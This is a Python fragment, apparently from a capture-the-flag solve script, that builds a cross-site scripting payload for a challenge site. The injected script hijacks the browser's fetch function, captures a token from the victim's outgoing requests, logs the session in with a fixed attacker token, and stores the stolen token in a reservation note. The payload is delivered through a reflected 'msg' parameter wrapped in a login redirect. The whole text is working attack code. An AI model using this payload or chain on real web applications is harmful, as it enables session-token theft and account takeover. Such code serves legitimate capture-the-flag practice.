payload = """<script>let F=fetch;fetch=async(u,o)=>{try{if(o&&typeof o.body==='string'){let t=JSON.parse(o.body).token;if(t){await F('/login/token',{method:'POST',credentials:'include',body:new URLSearchParams('token=F2ClQwAkiRcKCWOEM4MvKJTgM_9O2YF5')});await F('/reserve',{method:'POST',credentials:'include',body:new URLSearchParams({day:'x',meal:'Lunch',note:t})});}}}catch(e){}return F(u,o)};</script>"""

status_url = (
    "https://cite-6-resto-5467e21bad37.challs.alphabit.club:9305/status/?msg="
    + urllib.parse.quote(payload, safe="")
)
ref = "../login?return_to=" + urllib.parse.quote(status_url, safe="")
